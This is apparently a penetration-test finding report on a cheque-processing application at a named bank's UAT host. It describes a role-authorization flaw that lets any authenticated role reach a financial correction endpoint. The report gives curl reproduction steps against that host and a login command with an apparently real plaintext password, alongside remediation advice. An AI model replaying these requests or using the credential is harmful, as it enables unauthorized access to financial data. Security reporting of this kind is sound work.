# CAND-10 — BFLA: UpdateCorrection Endpoint Reachable by All Roles

## Summary
**CVSS 3.1: 8.1 (High)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (any authenticated role)
- User interaction: None
- Scope: Unchanged
- Confidentiality: High (financial correction data)
- Integrity: High (financial write endpoint reachable)
- Availability: None

---

## Summary
The Data Enrichment Correction update endpoint (`POST /Inward/Inward/UpdateCorrection`) is a **Maker-only function** (financial data correction: amount, payee, cheque number, MICR, etc.), but **all four roles** (Maker, Checker, Report, Admin) can reach the controller logic (HTTP 500 = validation error on invalid ITEM_ID, not Access Denied).

---

## Affected Endpoint
| Endpoint | Purpose | UI Access | API Access |
|----------|---------|-----------|------------|
| `POST /Inward/Inward/UpdateCorrection` | Save cheque corrections (amount, payee, cheque no, MICR, etc.) | Maker only | ✅ All roles (500 = controller logic) |

---

## Steps to Reproduce

**Step 1 — Login as ANY role (Maker, Checker, Report, Admin):**
```bash
python3 cp_login.py C54369 "ModiModi@007"
```

**Step 2 — Stamp DataEnrichmentCorrection page:**
```bash
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SetNavigationStamp" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "menuUrl=~/Inward/Inward/DataEnrichmentCorrection"
```

**Step 3 — Call UpdateCorrection with bogus ITEM_ID:**
```bash
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/UpdateCorrection" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "SelectedCheque.ITEM_ID=999999999&txtChequeNo=000100&txtAmount=1000.00&txtPayee=TEST&__RequestVerificationToken=<TOKEN>"
```

**Expected (vulnerable) — HTTP 500, empty body, `denied=false`:**
- The 500 is a **server exception** from controller logic (null reference on invalid ITEM_ID)
- Not Access Denied (which would be 302 → `/Account/Account/AccessDenied`)
- Field validation runs inside controller (JS requires ChequeNo, Amount, MICR, ShortAcNo, TrnCode, ChequeDate, Payee, DraweeAccountNo, CustomerName)

### Verification (All 4 Roles)
| Role | UpdateCorrection Response | Page Access |
|------|---------------------------|-------------|
| Admin | HTTP 500, denied=false | ✅ Has page |
| Maker | HTTP 500, denied=false | ✅ Has page |
| Checker | HTTP 500, denied=false | ❌ No page |
| Report | HTTP 500, denied=false | ❌ No page |

---

## Impact
- **Financial integrity bypass** — any role can reach cheque correction write logic
- **Combined with CAND-08** — full Data Enrichment flow (read + write) unguarded
- **Amount/payee/MICR manipulation** possible if valid ITEM_ID supplied

---

## Root Cause
Missing `[Authorize(Roles = "Maker")]` on `UpdateCorrection` action. Page-level nav-stamp enforces UI, but API endpoint is unguarded.

---

## Remediation
1. Add `[Authorize(Roles = "Maker")]` to `UpdateCorrection` action
3. Validate caller role matches function ownership
3. Add server-side validation on financial fields (amount, payee, MICR)

---

## References
- Validation record: `state/validations/CAND-10.json`
- Related: CAND-08 (GetAccountDetails BFLA), CAND-06 (systemic BFLA)
- Evidence: `recon/corr_update_maker.txt`, `corr_update_checker.txt`, `corr_update_report.txt`, `corr_update_admin.txt`, `cp_correction_update.py`